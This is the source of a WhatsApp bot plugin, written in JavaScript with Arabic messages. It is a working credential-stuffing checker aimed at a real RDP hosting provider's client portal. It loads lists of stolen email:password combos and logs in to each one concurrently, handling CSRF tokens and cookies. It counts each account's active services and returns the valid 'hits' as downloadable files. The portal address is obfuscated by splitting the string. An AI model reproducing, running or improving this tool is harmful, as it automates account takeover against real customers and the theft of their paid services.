import { generateWAMessageFromContent } from '@whiskeysockets/baileys';
import 'fs';
import 'path';
import 'os';

function _r(s) {
  return s.split('+').map(t => t.trim().replace(/[()']/g, '')).join('')
}

const BASE_URL = _r("('https') + '://' + 'portal' + ('.') + '99rdp' + ('.') + 'com'")

const sessions = new Map()
const TTL = 5 * 60 * 1000

function setSession(key, data) {
  sessions.set(key, { ...data, ts: Date.now() })
  setTimeout(() => sessions.delete(key), TTL)
}

function getSession(key) {
  const s = sessions.get(key)
  if (!s) return null
  if (Date.now() - s.ts > TTL) { sessions.delete(key); return null }
  return s
}

async function loginCheck(email, password) {
  ;
  const cookieJar = []
  const ua = 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Mobile Safari/537.36'

  const getCookieHeader = () => cookieJar.map(c => `${c.name}=${c.value}`).join('; ')
  const storeCookies = (res) => {
    const sc = res.headers.getSetCookie ? res.headers.getSetCookie() : []
    sc.forEach(c => {
      const [pair] = c.split(';')
      const idx = pair.indexOf('=')
      cookieJar.push({ name: pair.slice(0, idx), value: pair.slice(idx + 1) })
    })
  }

  const loginUrl = `${BASE_URL}/login`
  const r1 = await fetch(loginUrl, {
    headers: { 'User-Agent': ua, 'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9' },
    redirect: 'manual'
  })
  storeCookies(r1)
  const html1 = await r1.text()
  const tokenMatch = html1.match(/csrfToken = '([^']+)'/)
  if (!tokenMatch) throw new Error('no_csrf')
  const token = tokenMatch[1]

  const body = new URLSearchParams({ token, username: email, password }).toString()
  const r2 = await fetch(loginUrl, {
    method: 'POST',
    headers: {
      'User-Agent': ua,
      'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9',
      'Content-Type': 'application/x-www-form-urlencoded',
      'Origin': BASE_URL,
      'Referer': loginUrl,
      'Cookie': getCookieHeader()
    },
    body,
    redirect: 'manual'
  })
  storeCookies(r2)
  const html2 = await r2.text()
  const location = r2.headers.get('location') || ''

  if (html2.includes('ᥣ᥆𝗀𝗂ᥒ ժᥱ𝗍ᥲ𝗂ᥣ𐑈 𝗂ᥒᥴ᥆ꭇꭇᥱᥴ𝗍')) {
    return { status: 'bad' }
  }

  const isLogged = location.includes('clientarea') || html2.toLowerCase().includes('logout') || (r2.status >= 300 && r2.status < 400)
  if (!isLogged) return { status: 'unknown' }

  const sv = await fetch(`${BASE_URL}/clientarea.php?action=services`, {
    headers: { 'User-Agent': ua, 'Cookie': getCookieHeader(), 'Referer': `${BASE_URL}/clientarea.php` }
  })
  storeCookies(sv)
  const svHtml = await sv.text()

  if (svHtml.includes('ᥒ᥆ ᥲᥴ𝗍𝗂᥎ᥱ ᥉ᥱꭇ᥎𝗂ᥴᥱ𐑈 𝖿᥆ᥙᥒժ') || svHtml.includes('tabindex="0" href="cart.php"')) {
    return { status: 'free' }
  }

  const svcMatches = [...svHtml.matchAll(/Status:.*?<\/span>\s*<span[^>]*>(.*?)<\/span>/gs)]
  const cnt = svcMatches.length
  if (cnt === 0) return { status: 'free' }
  return { status: 'hit', count: cnt }
}

async function sendList(conn, chatId, quoted, title, sections, btnTitle) {
  try {
    const btn = {
      name: 'single_select',
      buttonParamsJson: JSON.stringify({ title: btnTitle, sections }),
    }
    const msg = generateWAMessageFromContent(chatId, {
      viewOnceMessage: {
        message: {
          interactiveMessage: {
            body: { text: title },
            footer: { text: ' Bot Footer' },
            nativeFlowMessage: { buttons: [btn] },
          },
        },
      },
    }, { userJid: conn.user.jid, quoted })
    return conn.relayMessage(chatId, msg.message, { messageId: msg.key.id })
  } catch {
    let text = title + '\n\n'
    sections.forEach(sec => {
      text += `*${sec.title}*\n`
      sec.rows.forEach(r => { text += `  • *${r.id}* — ${r.title}\n` })
    })
    return conn.sendMessage(chatId, { text }, { quoted })
  }
}

let handler = async (m, { conn, args, text, usedPrefix, command }) => {
  const chatId = m.chat
  const sender = m.sender

  if (command === 'فحص99' || command === 'check99') {
    if (!text) {
      return conn.sendMessage(chatId, {
        text: `* *أرســـل ملــف الكومبـــو أو الصقـــه*\n\n*الاستخـــدام:*\n${usedPrefix}${command} *email:pass*\n*أو أرســـل ملــف .txt كــرد علــى الأمـــر*`
      }, { quoted: m })
    }
    const lines = text.split('\n').map(l => l.trim()).filter(l => l.includes(':'))
    if (!lines.length) {
      return conn.sendMessage(chatId, { text: '*مفيـــش حسابـــات صــح بصيغـــة email:pass*' }, { quoted: m })
    }
    setSession(sender + ':99rdp', { lines, index: 0, results: { hit: [], free: [], bad: 0, unknown: 0, error: 0 } })
    await m.react('⏳')
    const sections = [{
      title: 'ببــدأ الفحــص',
      rows: [{ id: `.فحص99_بدء 99rdp`, title: `فحص ${lines.length} حساب` }]
    }]
    return sendList(conn, chatId, m, ` *تم تحميل ${lines.length} حساب*\nهل تريد بدء الفحص الآن؟`, sections, 'ابــدأ الفحــص')
  }

  if (command === 'فحص99_بدء' || command === 'check99_start') {
    const sess = getSession(sender + ':99rdp')
    if (!sess) return conn.sendMessage(chatId, { text: '*الجلســة انتهــت أو مفيــش حســابات اتبعتت*' }, { quoted: m })
    await m.react('⏳')

    const results = { hit: [], free: [], bad: 0, unknown: 0, error: 0 }
    let processed = 0
    const total = sess.lines.length

    const concurrency = 2
    let idx = 0

    const worker = async () => {
      while (idx < sess.lines.length) {
        const myIdx = idx++
        const ln = sess.lines[myIdx]
        const [em, pw] = ln.split(':', 2)
        if (!em || !pw) continue
        try {
          const r = await loginCheck(em, pw)
          if (r.status === 'hit') results.hit.push({ em, pw, count: r.count })
          else if (r.status === 'free') results.free.push({ em, pw })
          else if (r.status === 'bad') results.bad++
          else results.unknown++
        } catch {
          results.error++
        }
        processed++
        if (processed % 10 === 0) {
          try { await conn.sendMessage(chatId, { text: `*⏳ تقدم الفحص: ${processed}/*${total}` }, { quoted: m }) } catch {}
        }
      }
    }

    await Promise.all(Array.from({ length: concurrency }, worker))

    let out = `* *انتهى الفحص*\n\n`
    out += ` *الإجمالي:* ${total}\n`
    out += ` *Hits:* ${results.hit.length}\n`
    out += ` *Free:* ${results.free.length}\n`
    out += ` *Bad:* ${results.bad}\n`
    out += ` *Unknown:* ${results.unknown}\n`
    out += `️ *Errors:* ${results.error}\n`

    if (results.hit.length) {
      out += `\n *أول 10 Hits:*\n`
      results.hit.slice(0, 10).forEach((h, i) => {
        out += `${i + 1}. ${h.em}:${h.pw} — ${h.count} خدمـــة\n`
      })
    }

    await m.react('')

    const files = []
    if (results.hit.length) files.push({ buffer: Buffer.from(results.hit.map(h => `${h.em}:${h.pw} : ${h.count}`).join('\n')), extension: 'txt', name: 'hits.txt' })
    if (results.free.length) files.push({ buffer: Buffer.from(results.free.map(f => `${f.em}:${f.pw}`).join('\n')), extension: 'txt', name: 'free.txt' })

    await conn.sendMessage(chatId, { text: out }, { quoted: m })

    for (const f of files) {
      try {
        await conn.sendMessage(chatId, {
          document: f.buffer,
          fileName: f.name,
          mimetype: 'text/plain'
        }, { quoted: m })
      } catch {}
    }

    const sections = [{
      title: ' إعادة',
      rows: [{ id: `.فحص99`, title: 'افحــص قايمــة جديــدة' }]
    }]
    return sendList(conn, chatId, m, out, sections, 'خيارات')
  }
}

handler.help = ['فحص99 <كومبو>', 'فحص99_بدء']
handler.tags = ['أدوات']
handler.command = ['فحص99', 'check99', 'فحص99_بدء', 'check99_start']
handler.limit = 2

export default handler